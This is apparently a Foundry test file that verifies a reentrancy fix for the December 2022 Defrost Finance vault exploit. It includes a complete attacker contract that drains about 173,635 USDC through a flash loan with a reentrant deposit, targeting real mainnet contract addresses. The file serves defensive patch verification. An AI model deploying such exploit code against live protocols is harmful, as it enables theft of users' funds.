// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Defrost Finance (Dec 2022) lendingSwitchErc20 exploit.
//
// The fix (patch/fix.diff): flashLoan, deposit, withdraw and redeem in baseSuperToken.sol
// carry the `nonReentrant` modifier the contract already inherits (and already uses on
// depositETH / withdrawETH / redeemETH). The patched runtime in patch/runtime/<address>.hex
// is the patched source (patch/src/...) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-12-Defrost_exp --match-path test/Defrost_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface ILSW {
    function maxFlashLoan(address token) external view returns (uint256);
    function flashFee(address token, uint256 amount) external view returns (uint256);
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data) external returns (bool);
    function deposit(uint256 amount, address to) external returns (uint256);
    function withdraw(uint256 value, address receiver, address owner) external returns (uint256);
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256);
    function totalAssets() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function convertToAssets(uint256 shares) external view returns (uint256);
}

IERC20Like constant USDC = IERC20Like(0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E);
ILSW constant LSW = ILSW(0xfF152e21C5A511c478ED23D1b89Bb9391bE6de96);
IPairLike constant PAIR = IPairLike(0xf4003F4efBE8691B60249E6afbD307aBE7758adb);
IERC20Like constant AUSDC = IERC20Like(0x625E7708f30cA75bfd92586e17077590C60eb4cD);

/// The DeFiHackLabs attack from test/Defrost_exp.sol (ContractTest.testExploit / joeCall /
/// onFlashLoan), moved into its own contract so it can run against both versions. Same code
/// as the Playground's synthetic exploit `DefrostDrain`.
contract DefrostAttacker {
    uint256 flashLoanAmount;
    uint256 flashLoanFee;
    uint256 depositAmount;

    function run() external {
        flashLoanAmount = LSW.maxFlashLoan(address(USDC));
        flashLoanFee = LSW.flashFee(address(USDC), flashLoanAmount);
        PAIR.swap(0, flashLoanAmount + flashLoanFee, address(this), new bytes(1));
    }

    function joeCall(address, uint256, uint256, bytes calldata) external {
        LSW.flashLoan(address(this), address(USDC), flashLoanAmount, new bytes(1));
        LSW.redeem(depositAmount, address(this), address(this));
        USDC.transfer(msg.sender, (flashLoanAmount + flashLoanFee) * 1000 / 997 + 1000);
    }

    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external returns (bytes32) {
        USDC.approve(address(LSW), type(uint256).max);
        depositAmount = LSW.deposit(flashLoanAmount, address(this));
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}

/// An honest ERC-3156 borrower: takes the loan, repays principal + fee, does nothing else.
contract HonestBorrower {
    function borrow(uint256 amount) external {
        LSW.flashLoan(address(this), address(USDC), amount, "");
    }

    function onFlashLoan(address, address, uint256 amount, uint256 fee, bytes calldata) external returns (bytes32) {
        require(USDC.balanceOf(address(this)) >= amount + fee, "loan not received");
        USDC.approve(address(LSW), amount + fee);
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}

contract DefrostPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xff152e21c5a511c478ed23d1b89bb9391be6de96.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8551", 24_003_940);
        vm.label(address(LSW), "lendingSwitchErc20");
        vm.label(address(USDC), "USDC.e");
        vm.label(address(AUSDC), "aUSDC");
        vm.label(address(PAIR), "JoePair USDC/WAVAX");
    }

    function _applyPatch() internal {
        vm.etch(address(LSW), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched vault is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsVault() public {
        uint256 assetsBefore = LSW.totalAssets();
        DefrostAttacker attacker = new DefrostAttacker();
        attacker.run();
        uint256 profit = USDC.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: vault totalAssets before", assetsBefore, 6);
        emit log_named_decimal_uint("vulnerable: vault totalAssets after", LSW.totalAssets(), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", profit, 6);
        assertEq(profit, 173_635_816_661, "attacker keeps ~173,635.82 USDC");
        assertLt(LSW.totalAssets() + 170_000e6, assetsBefore, "vault lost > 170k USDC");
    }

    /// The patched vault: the reentrant deposit hits the lock, the whole attack reverts and
    /// the vault keeps every asset and share.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 assetsBefore = LSW.totalAssets();
        uint256 aBefore = AUSDC.balanceOf(address(LSW));
        uint256 supplyBefore = LSW.totalSupply();
        DefrostAttacker attacker = new DefrostAttacker();

        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: vault totalAssets before", assetsBefore, 6);
        emit log_named_decimal_uint("patched: vault totalAssets after", LSW.totalAssets(), 6);
        emit log_named_decimal_uint("patched: attacker USDC", USDC.balanceOf(address(attacker)), 6);
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(LSW.balanceOf(address(attacker)), 0, "no shares minted to the attacker");
        assertEq(AUSDC.balanceOf(address(LSW)), aBefore, "vault's Aave position untouched");
        assertEq(LSW.totalAssets(), assetsBefore, "vault totalAssets unchanged");
        assertEq(LSW.totalSupply(), supplyBefore, "share supply unchanged");
    }

    /// The patch keeps the vault working: an honest deposit mints shares at the fair rate and
    /// redeeming them returns the deposit (minus rounding); withdraw works too.
    function test_patched_depositRedeemWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USDC), alice, 10_000e6);

        vm.startPrank(alice);
        USDC.approve(address(LSW), type(uint256).max);
        uint256 shares = LSW.deposit(10_000e6, alice);
        assertGt(shares, 0, "shares minted");
        assertEq(LSW.balanceOf(alice), shares);
        emit log_named_uint("patched: shares for 10,000 USDC", shares);

        uint256 got = LSW.redeem(shares / 2, alice, alice);
        emit log_named_decimal_uint("patched: redeemed half the shares for USDC", got, 6);
        assertApproxEqAbs(got, 5_000e6, 2, "half the shares redeem ~5,000 USDC");

        LSW.withdraw(4_000e6, alice, alice);
        vm.stopPrank();
        assertApproxEqAbs(USDC.balanceOf(alice), 9_000e6, 2, "alice withdrew 9,000 USDC in total");
        assertGt(LSW.balanceOf(alice), 0, "alice still holds the rest of her shares");
    }

    /// The patch keeps ERC-3156 flash loans working for a borrower that just repays: the vault
    /// ends up with its assets plus the 0.01% fee, and the lock is released afterwards.
    function test_patched_honestFlashLoanStillWorks() public {
        _applyPatch();
        uint256 amount = 100_000e6;
        uint256 fee = LSW.flashFee(address(USDC), amount);
        HonestBorrower b = new HonestBorrower();
        deal(address(USDC), address(b), fee);
        uint256 assetsBefore = LSW.totalAssets();

        b.borrow(amount);

        emit log_named_decimal_uint("patched: flash fee earned by the vault", LSW.totalAssets() - assetsBefore, 6);
        assertApproxEqAbs(LSW.totalAssets(), assetsBefore + fee, 2, "vault earns the flash fee");
        assertEq(USDC.balanceOf(address(b)), 0, "borrower repaid principal + fee");

        // the lock was released: a normal deposit right after succeeds
        address carol = makeAddr("carol");
        deal(address(USDC), carol, 1_000e6);
        vm.startPrank(carol);
        USDC.approve(address(LSW), type(uint256).max);
        assertGt(LSW.deposit(1_000e6, carol), 0, "deposit after a flash loan works");
        vm.stopPrank();
    }
}
